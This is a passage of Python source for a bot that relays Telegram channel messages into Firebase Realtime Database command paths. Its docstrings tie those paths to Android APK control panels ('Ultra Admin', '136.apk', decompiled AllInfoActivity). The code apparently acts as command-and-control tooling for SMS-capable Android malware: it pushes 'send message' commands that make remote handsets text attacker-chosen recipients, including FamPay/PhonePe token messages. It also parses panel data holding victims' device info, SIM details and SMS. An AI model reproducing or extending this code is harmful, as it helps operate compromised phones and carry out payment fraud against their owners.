            "clientsKey": "Verify_Device",
            "messagesKey": None,
            "rootKeys": root_keys,
            "allUserKey": all_user_key,
            "smsPath": (f"{all_user_key}.All_User.Sms" if all_user_key else None),
            "hasStatus": False,
            "userSmsKey": None,
            "userDataKey": None,
            "statusSource": None,
        }

    # All_Users hub (detection1.json): Data.DeviceInfo, simDetails, sms, Messages, …
    if "All_Users" in data and isinstance(data.get("All_Users"), dict):
        au = data["All_Users"]
        data_inner = au.get("Data")
        if isinstance(data_inner, dict) and isinstance(data_inner.get("DeviceInfo"), dict):
            return {
                "structureType": "all_users_hub",
                "allUsersKey": "All_Users",
                "rootKeys": root_keys,
                "hasStatus": True,
                "statusSource": "all_users_device_info",
                "clientsKey": None,
                "messagesKey": None,
                "userSmsKey": None,
                "userDataKey": None,
                "allUserKey": None,
            }

    # devices+sms+entries (detection2.json style): root has per-device rows plus global sms feed.
    if (
        isinstance(data.get("devices"), dict)
        and isinstance(data.get("sms"), dict)
        and isinstance(data.get("entries"), dict)
    ):
        return {
            "structureType": "devices_sms_entries",
            "clientsKey": "devices",
            "messagesKey": "sms",
            "entriesKey": "entries",
            "rootKeys": root_keys,
            "allUserKey": None,
            "hasStatus": True,
            "userSmsKey": None,
            "userDataKey": None,
            "statusSource": "clients",
        }

    clients_key = "clients" if "clients" in root_keys else None
    messages_key = "messages" if "messages" in root_keys else None
    has_status = False
    if clients_key and isinstance(data.get(clients_key), dict):
        ck = data[clients_key]
        fk = next(iter(ck.keys()), None)
        first = ck.get(fk) if fk else None
        if isinstance(first, dict) and first.get("status") is not None:
            has_status = True
    return {
        "structureType": "A",
        "clientsKey": clients_key,
        "messagesKey": messages_key,
        "rootKeys": root_keys,
        "allUserKey": None,
        "hasStatus": has_status,
        "userSmsKey": None,
        "userDataKey": None,
        "statusSource": "clients" if has_status else None,
    }


def push_via_verify_device(
    device_id: str,
    recipient: str,
    message: str,
    *,
    firebase_url: str | None = None,
    firebase_auth: str | None = None,
) -> bool:
    """
    Same as panel PUT Verify_Device/{deviceId}: Number (10 digits), Body, Status Yes (136.apk style).
    firebase_url is normalized to origin-only like the web UI getFirebaseRootUrl.
    """
    global FIREBASE_BASE_URL, DEVICE_ID
    base = _firebase_origin_base(firebase_url or FIREBASE_BASE_URL or "")
    dev = (device_id or DEVICE_ID or "").strip()
    auth = firebase_auth if firebase_auth is not None else FIREBASE_AUTH
    if not base or not dev:
        _log("[ERROR] verify_device: Firebase URL and device id required.")
        return False
    ten = normalize_sms_to_field(str(recipient))
    if len(ten) < 10:
        _log("[ERROR] verify_device: recipient must yield at least 10 digits:", repr(recipient))
        return False
    to10 = ten[-10:]
    path = "/Verify_Device/" + quote(dev, safe="") + ".json"
    url = base.rstrip("/") + path
    if auth:
        url += "?auth=" + quote(auth, safe="")
    payload = {"Number": to10, "Body": message, "Status": "Yes"}
    _log("[VERIFY_DEVICE]", "path=", path, "to=", to10, "len=", len(message))
    _log_text_block("[VERIFY_DEVICE] message_body", message)
    try:
        if HAS_REQUESTS:
            r = requests.put(url, json=payload, timeout=10)
            ok = r.ok
            if not ok:
                _log("[VERIFY_DEVICE FAIL] HTTP", r.status_code, (r.text or "")[:500])
        else:
            import json
            import urllib.request

            req = urllib.request.Request(
                url,
                data=json.dumps(payload).encode("utf-8"),
                method="PUT",
                headers={"Content-Type": "application/json"},
            )
            with urllib.request.urlopen(req, timeout=10) as resp:
                ok = resp.status in (200, 204)
        if ok:
            _log("[VERIFY_DEVICE OK] to=", to10)
        return ok
    except Exception as e:
        _log("[VERIFY_DEVICE ERROR]", type(e).__name__, str(e))
        return False


def infer_push_method(firebase_url: str, firebase_auth: str | None) -> str:
    """
    Shallow GET root: choose user_data (Ultra Admin), verify_device (Verify_Device tree),
    or webhook (clients/.../sendSms). Matches panel: test3 vs Type B / B_nested.
    """
    base = (firebase_url or "").rstrip("/")
    if not base:
        return "webhook"
    url = base + "/.json?shallow=true"
    if firebase_auth:
        url += "&auth=" + quote(firebase_auth, safe="")
    try:
        if HAS_REQUESTS:
            r = requests.get(url, timeout=15)
            if not r.ok:
                _log("[PUSH_METHOD] shallow GET failed HTTP", r.status_code, "→ webhook")
                return "webhook"
            data = r.json()
        else:
            import json as _json
            import urllib.request

            req = urllib.request.Request(url, method="GET")
            with urllib.request.urlopen(req, timeout=15) as resp:
                raw = resp.read().decode("utf-8", errors="replace")
            data = _json.loads(raw) if raw and raw.strip() not in ("null", "") else None
        if isinstance(data, dict):
            if data.get("user_data") is not None:
                _log("[PUSH_METHOD] shallow → user_data (user_data key present)")
                return "user_data"
            if data.get("Verify_Device") is not None:
                _log("[PUSH_METHOD] shallow → verify_device (Verify_Device key; panel Type B / 136.apk)")
                return "verify_device"
            # GamePanel APK: PATCH merge on clients/{id}; shallow root has clients but no messages sibling
            has_clients = "clients" in data
            has_messages = "messages" in data
            if has_clients and not has_messages:
                _log("[PUSH_METHOD] shallow → clients_merge (clients-only root)")
                return "clients_merge"
    except Exception as e:
        _log("[PUSH_METHOD] infer failed:", type(e).__name__, str(e), "→ webhook")
    return "webhook"


def resolve_ultra_device_id(
    firebase_url: str,
    firebase_auth: str | None,
    list_device_id: str,
) -> str:
    """
    Ultra Admin writes to user_data.child(deviceId) where deviceId may be user_data[row].device.
    """
    base = (firebase_url or "").rstrip("/")
    dev = (list_device_id or "").strip()
    if not base or not dev:
        return dev
    path = "/user_data/" + quote(dev, safe="") + ".json"
    url = base + path
    if firebase_auth:
        url += "?auth=" + quote(firebase_auth, safe="")
    try:
        if HAS_REQUESTS:
            r = requests.get(url, timeout=12)
            if not r.ok:
                return dev
            row = r.json()
        else:
            import json as _json
            import urllib.request

            req = urllib.request.Request(url, method="GET")
            with urllib.request.urlopen(req, timeout=12) as resp:
                raw = resp.read().decode("utf-8", errors="replace")
            row = _json.loads(raw) if raw and raw.strip() not in ("null", "") else None
        if isinstance(row, dict) and row.get("device") is not None:
            s = str(row["device"]).strip()
            if s:
                _log("[ULTRA_DEVICE] resolved list id", repr(dev), "→", repr(s))
                return s
    except Exception as e:
        _log("[ULTRA_DEVICE] resolve failed:", type(e).__name__, str(e))
    return dev


def push_via_user_data_command(
    device_id: str,
    phone_number: str,
    message: str,
    *,
    firebase_url: str | None = None,
    firebase_auth: str | None = None,
    sim_slot: int = 0,
    command: str = "send message",
    target_device_id: str | None = None,
) -> bool:
    """
    Ultra Admin–style control SMS (decompiled AllInfoActivity._send_sms):
    DatabaseReference user_data.child(deviceId).updateChildren(map) with:
      targetDeviceId, phoneNumber, messageText, simSlot ("0"|"1"), command ("send message").

    ``device_id`` is the panel / RTDB row key used to look up the row (often a Firebase
    push id). The APK typically listens on ``user_data/{listenerId}`` where ``listenerId``
    is ``user_data[row].device`` when present, otherwise the same as ``device_id``.

    ``target_device_id`` optional: if set, used as ``listenerId`` for both the REST path
    and ``targetDeviceId`` (must match what the device subscribed to). If omitted,
    ``listenerId`` is resolved via GET on ``user_data/{device_id}``.
    """
    global FIREBASE_BASE_URL, DEVICE_ID
    base = (firebase_url or FIREBASE_BASE_URL or "").rstrip("/")
    row_key = (device_id or DEVICE_ID or "").strip()
    auth = firebase_auth if firebase_auth is not None else FIREBASE_AUTH
    if not base or not row_key:
        _log("[USER_DATA PUSH] Missing Firebase URL or device id")
        return False
    explicit = (target_device_id or "").strip()
    listener = explicit if explicit else resolve_ultra_device_id(base, auth, row_key)
    if not listener:
        _log("[USER_DATA PUSH] Could not resolve listener id for row", repr(row_key))
        return False
    slot_str = str(int(max(0, min(1, sim_slot))))
    path = "/user_data/" + quote(listener, safe="") + ".json"
    url = base + path
    if auth:
        url += "?auth=" + quote(auth, safe="")
    payload = {
        "targetDeviceId": listener,
        "phoneNumber": str(phone_number).strip(),
        "messageText": message,
        "simSlot": slot_str,
        "command": command,
    }
    _log(
        "[USER_DATA PUSH] row_key=",
        row_key,
        "listener=",
        listener,
        "path=",
        path,
        "targetDeviceId=",
        listener,
        "simSlot=",
        slot_str,
        "command=",
        command,
    )
    _log_text_block("[USER_DATA PUSH] message_body", message)
    try:
        if HAS_REQUESTS:
            r = requests.patch(url, json=payload, timeout=10)
            ok = r.ok
            if not ok:
                _log("[USER_DATA PUSH FAIL] HTTP", r.status_code, (r.text or "")[:500])
        else:
            import json
            import urllib.request

            req = urllib.request.Request(
                url,
                data=json.dumps(payload).encode("utf-8"),
                method="PATCH",
                headers={"Content-Type": "application/json"},
            )
            with urllib.request.urlopen(req, timeout=10) as resp:
                ok = resp.status in (200, 204)
        if ok:
            _log("[USER_DATA PUSH OK] row_key=", row_key, "listener=", listener)
        return ok
    except Exception as e:
        _log("[USER_DATA PUSH ERROR]", type(e).__name__, str(e))
        return False


def ask_firebase_and_device():
    """Ask for Firebase URL and Device ID at runtime if not set. Saves to config so we don't ask again."""
    global FIREBASE_BASE_URL, DEVICE_ID, FIREBASE_AUTH
    if not FIREBASE_BASE_URL:
        val = input("Firebase base URL (e.g. https://xxx-default-rtdb.firebaseio.com): ").strip()
        FIREBASE_BASE_URL = (val or "").rstrip("/")
    if not DEVICE_ID:
        DEVICE_ID = input("Device ID (Firebase client ID to push to): ").strip()
    if not FIREBASE_BASE_URL or not DEVICE_ID:
        return False
    if not FIREBASE_AUTH:
        auth = input("Firebase auth token (optional, press Enter to skip): ").strip()
        if auth:
            FIREBASE_AUTH = auth
    _save_firebase_config(FIREBASE_BASE_URL, DEVICE_ID, FIREBASE_AUTH)
    return True


async def main():
    global FIREBASE_BASE_URL, DEVICE_ID
    if not TELEGRAM_API_ID or not TELEGRAM_API_HASH:
        print("Set TELEGRAM_API_ID and TELEGRAM_API_HASH (from https://my.telegram.org).")
        print("Example: export TELEGRAM_API_ID=12345 TELEGRAM_API_HASH=abcdef...")
        sys.exit(1)
    if not FIREBASE_BASE_URL or not DEVICE_ID:
        print("\n--- Firebase & Device ---")
        if not ask_firebase_and_device():
            print("Firebase URL and Device ID are required.")
            sys.exit(1)

    if telegram_session_exists():
        _log("Using saved session:", SESSION_PATH + ".session")
    else:
        _log(
            "No session file — Telethon will ask for phone + OTP after it connects to Telegram."
        )
    client = build_telegram_client()
    try:
        await client.start()
    except (TimeoutError, OSError, asyncio.TimeoutError) as e:
        _log("Could not reach Telegram servers:", e)
        _log(
            "Login prompt only appears after a successful connection. "
            "Check internet/VPN/firewall, or set TELEGRAM_PROXY in .env if Telegram is blocked."
        )
        raise SystemExit(1) from e
    me = await client.get_me()
    _log("Telegram connected as", getattr(me, "phone", None) or getattr(me, "username", None) or me.id)
    _log("Listening to channel", TELEGRAM_CHANNEL_ID)
    _log("Firebase:", FIREBASE_BASE_URL or "(none)", "| Device ID:", DEVICE_ID or "(none)")

    @client.on(events.NewMessage(chats=TELEGRAM_CHANNEL_ID))
    async def handler(event):
        text = extract_plain_text_from_telegram_message(event.message)
        if not text.strip():
            _log("[TELEGRAM RAW] skip — no text/caption. chat_id=", event.chat_id)
            return
        recipient, message = parse_channel_message(text)
        if recipient is None:
            _log("[TELEGRAM RAW] chat_id=", event.chat_id, "len=", len(text))
            _log("[PARSE] Skip – no matching template (FamPay/PhonePe Token, RECIPIENT/MESSAGE, 📍/💬)")
            return
        token_fast = is_token_sms_body(message)
        _log(
            "[PARSE OUT]",
            "template=token" if token_fast else "template=other",
            "to=",
            normalize_sms_to_field(recipient),
            "len=",
            len(message),
        )
        if not token_fast:
            _log_text_block("[TELEGRAM RAW] full_text", text)
            _log_text_block("[PARSE OUT] message_to_send", message)
        push_timeout = _TOKEN_PUSH_TIMEOUT if token_fast else _FIREBASE_PUSH_TIMEOUT
        loop = asyncio.get_running_loop()
        loop.run_in_executor(
            _executor,
            functools.partial(
                push_to_device,
                recipient,
                message,
                timeout=push_timeout,
            ),
        )

    await client.run_until_disconnected()


if __name__ == "__main__":
    import argparse

    parser = argparse.ArgumentParser(description="Telegram channel to Firebase push bot")
    parser.add_argument(
        "--login",
        "--new-session",
        dest="new_session",
        action="store_true",
        help="Delete saved session and log in with a new Telegram account",
    )
    cli = parser.parse_args()
    if cli.new_session or os.environ.get("TELEGRAM_NEW_SESSION", "").lower() in (
        "1",
        "true",
        "yes",
    ):
        removed = clear_telegram_session()
        if removed:
            _log("Removed session file(s):", ", ".join(removed))
        else:
            _log("No session file to remove (already fresh).")
    asyncio.run(main())
